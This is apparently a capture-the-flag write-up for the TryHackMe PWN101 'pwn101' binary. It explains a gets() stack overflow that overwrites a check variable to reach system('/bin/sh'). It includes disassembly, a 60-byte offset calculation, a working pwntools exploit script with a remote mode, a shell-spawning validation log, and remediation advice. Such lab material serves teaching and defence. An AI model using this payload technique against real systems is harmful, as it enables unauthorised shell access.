# TryHackMe — PWN101 / Task "pwn101" (buffer overflow #1)

**Binary:** `pwn101.pwn101` (ELF 64-bit, x86-64, PIE, not stripped)
**Class:** stack buffer overflow via `gets()` overwriting a local check variable
**Result:** `system("/bin/sh")` shell — no return-address control needed

---

## 1. Environment note (aarch64 host)

The lab host is **aarch64**, the challenge binary is **x86-64**. Running it natively fails:

```
qemu-x86_64: Could not open '/lib64/ld-linux-x86-64.so.2': No such file or directory
```

Run it under user-mode qemu with the x86-64 sysroot instead:

```
qemu-x86_64 -L /usr/x86_64-linux-gnu ./pwn101.pwn101
```

In pwntools: `process(['qemu-x86_64','-L','/usr/x86_64-linux-gnu','./pwn101.pwn101'])`.

## 2. Recon

```
checksec: Full RELRO | No canary | NX | PIE | not stripped
imports : gets, system, puts, setvbuf, exit
strings : "/bin/sh" @ 0xc3f
funcs   : banner, setup, main   (no win/flag function)
```

`gets` + `system` + a `/bin/sh` string, but **no** `win()` function, points at
"overflow a local to reach an existing `system` call" rather than a ret2win.

## 3. Root cause — `main()`

```asm
main:
  sub    rsp, 0x40                 ; stack frame; input buffer at rbp-0x40
  mov    dword [rbp-4], 0x539      ; CHECK variable = 0x539 (1337), at rbp-4
  call   setup / banner / puts...  ; prints the briyani prompt
  lea    rax, [rbp-0x40]
  mov    rdi, rax
  call   gets                      ; gets(buf)  <-- UNBOUNDED, no length limit
  cmp    dword [rbp-4], 0x539      ; is CHECK still 1337?
  jne    0x8f9                     ;   CHANGED -> shell branch
    puts("...ingredients...")
    mov edi, 0x539
    call exit                      ;   UNCHANGED -> message + exit(0x539)
0x8f9:
    puts("...gift...")
    lea  rdi, [rip+0x333]          ; 0x90c + 0x333 = 0xc3f = "/bin/sh"
    call system                    ; system("/bin/sh")   <-- WIN
```

The flaw: `gets()` writes into a 0x40-byte region but the dword at `rbp-4`
(the comparison sentinel) lives **inside the same frame, just past the buffer**.
The logic is inverted from intuition — the shell is the *failure* branch of the
check. So we don't need EIP/RIP control, a leak, or to defeat PIE/NX; we only
have to make `[rbp-4] != 0x539`.

## 4. Offset

```
buffer start : rbp-0x40
check var    : rbp-0x04
distance     : 0x40 - 0x04 = 0x3c = 60 bytes
```

60 bytes of filler reach the variable; the next bytes overwrite it. 61 bytes is
the minimum; sending 4 extra bytes (`"PWN!"`) is clean and unambiguous.

Index trace for the overwrite (payload `b"A"*60 + b"PWN!"`):

| payload byte | lands at      | effect                         |
|--------------|---------------|--------------------------------|
| 0..59        | rbp-0x40 .. rbp-0x05 | fills the buffer         |
| 60..63       | rbp-0x04 .. rbp-0x01 | CHECK = 0x214e5750 ("PWN!") |

`0x214e5750 != 0x539` → `cmp`/`jne` takes the branch to `system("/bin/sh")`.

## 5. Exploit

```python
#!/usr/bin/env python3
from pwn import *
context.binary = ELF('./pwn101.pwn101', checksec=False)
QEMU = ['qemu-x86_64', '-L', '/usr/x86_64-linux-gnu']

def start():
    if args.REMOTE:                 # python3 solution.py REMOTE HOST=<ip> PORT=<port>
        return remote(args.HOST, int(args.PORT))
    return process(QEMU + [context.binary.path])

payload = b"A" * (0x40 - 0x4) + b"PWN!"   # 60 filler + clobber the check var

io = start()
io.recvuntil(b"briyani:")
io.sendline(payload)
io.interactive()
```

## 6. Offline validation (before touching the box)

```
$ python3 solution.py <<< $'A...A PWN!\n id; uname -m'
Thanks, Here's a small gift for you <3     # shell branch reached
uid=1000(ajp) gid=1000(ajp) ...            # system("/bin/sh") executed
```

(`uname -m` reports `aarch64`: qemu runs the spawned `/bin/sh` child natively.
The x86-64 target itself is still emulated — this does not affect the exploit,
which never redirects control flow or depends on addresses.)

On the real target: `python3 solution.py REMOTE HOST=<ip> PORT=<port>`, then `cat flag*`.

## 7. Why the first attempt failed

Two separate bugs:
1. `process()` launched the x86-64 binary natively on aarch64 → instant exit 255 →
   `BrokenPipeError`/`EOFError` on the next `sendline`.
2. `p.sendline()` was called with **no argument**, sending only `\n`. The payload
   variable was computed but never transmitted, so the check stayed `0x539` and the
   program would have just printed the ingredient message and exited.

## 8. Remediation

- Replace `gets()` (no bounds) with `fgets(buf, sizeof buf, stdin)`.
- Don't rely on an in-frame sentinel for control decisions; compiler stack-protector
  (`-fstack-protector-strong`) would also catch the overwrite via a canary.
- Never ship a reachable `system("/bin/sh")`; gate sensitive actions on real auth.
